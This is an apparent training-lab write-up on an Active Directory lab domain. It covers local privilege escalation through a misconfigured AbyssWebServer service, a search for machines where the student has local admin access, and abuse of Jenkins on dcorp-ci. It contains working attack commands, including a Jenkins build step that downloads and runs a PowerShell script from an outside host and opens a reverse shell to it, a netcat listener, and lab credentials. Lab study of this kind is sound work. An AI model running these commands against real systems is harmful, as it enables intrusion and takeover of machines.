# LO5 — Local Privilege Escalation & Admin Access Discovery

**Category:** Local PrivEsc / Lateral Movement
**Tools:** PowerUp, PrivEscCheck, winPEAS, Find-PSRemotingLocalAdminAccess
**Target:** `dcorp-std201` (student VM), `dcorp-ci` (Jenkins), `dcorp-adminsrv`

---

## 🎯 Objective

1. Exploit a vulnerable service on `dcorp-studentx` to get local administrator
2. Identify machines in the domain where `student201` has local admin access
3. Abuse Jenkins on `172.16.3.11:8080` to get admin privileges on `dcorp-ci`

---

## 📋 Part 1 — Local PrivEsc via Service Abuse (AbyssWebServer)

### Discovery

**Option A — PowerUp:**
```powershell
C:\AD\Tools\InviShell\RunWithRegistryNonAdmin.bat
. C:\AD\Tools\PowerUp.ps1
Invoke-AllChecks
```

**Option B — winPEAS:**
```powershell
C:\AD\Tools\Loader.exe -Path C:\AD\Tools\winPEASx64.exe -args notcolor log
# Check output "out.txt" → Services Information section
```

**Option C — PrivEscCheck:**
```powershell
. C:\AD\Tools\PrivEscCheck.ps1
Invoke-PrivescCheck
```

**Vulnerable service found:**
```
Name          : AbyssWebServer
ImagePath     : C:\WebServer\Abyss Web Server\abyssws.exe -service
User          : LocalSystem
AccessRights  : AllAccess
IdentityRef   : Everyone
Status        : Stopped
```

### Exploitation

```powershell
# Abuse the service to add student201 to local Administrators
Invoke-ServiceAbuse -Name 'AbyssWebServer' -UserName 'dcorp\student201'
```

**Verify:**
```powershell
net localgroup Administrators
# → dcorp\student201 now listed
```

> **Logoff and login again** to apply the new group membership token.

---

## 📋 Part 2 — Find Machines Where student201 Has Local Admin

```powershell
C:\AD\Tools\InviShell\RunWithRegistryNonAdmin.bat
. C:\AD\Tools\Find-PSRemotingLocalAdminAccess.ps1
Find-PSRemotingLocalAdminAccess
```

**Result:**
```
dcorp-adminsrv
dcorp-std201
```

### Connecting to dcorp-adminsrv

**Method 1 — WinRS:**
```powershell
winrs -r:dcorp-adminsrv cmd
# Verify: set username / set computername
```

**Method 2 — PowerShell Remoting:**
```powershell
Enter-PSSession -ComputerName dcorp-adminsrv.dollarcorp.moneycorp.local
```

---

## 📋 Part 3 — Jenkins Abuse on dcorp-ci (172.16.3.11:8080)

### Login to Jenkins

- URL: `http://dcorp-ci.dollarcorp.moneycorp.local:8080/`
- Credentials: `builduser:builduser`
- Navigate: `Dashboard > any_project > Configure > Build Steps > Execute Windows batch command`

### Reverse Shell Setup

**On the student VM (attacker):**
1. Edit `C:\AD\Tools\Invoke-PowerShellTcp.ps1` — set your student VM IP as default
2. Host the file via HFS (`C:\AD\Tools`)
3. Start a listener:
   ```powershell
   C:\AD\Tools\netcat-win32-1.12\nc64.exe -lvp 443
   ```

**Jenkins build command (paste in the Execute step):**
```powershell
powershell.exe iex (iwr http://172.16.100.201/Invoke-PowerShellTcp.ps1 -UseBasicParsing);Power -Reverse -IPAddress 172.16.100.201 -Port 443
```

**Trigger the build → get a shell as `ciadmin` on `DCORP-CI`:**
```
Windows PowerShell running as user ciadmin on DCORP-CI
PS C:\Users\Administrator\.jenkins\workspace\Project9> whoami
dcorp\ciadmin
```

---

## 📌 Key Findings

| Item | Value |
|------|-------|
| Vulnerable service (local privesc) | **`AbyssWebServer`** |
| Admin access discovered | `dcorp-adminsrv`, `dcorp-std201` |
| Jenkins login | `builduser:builduser` |
| Jenkins service account | **`ciadmin`** |
| Script used for admin hunting | **`Find-PSRemotingLocalAdminAccess`** |
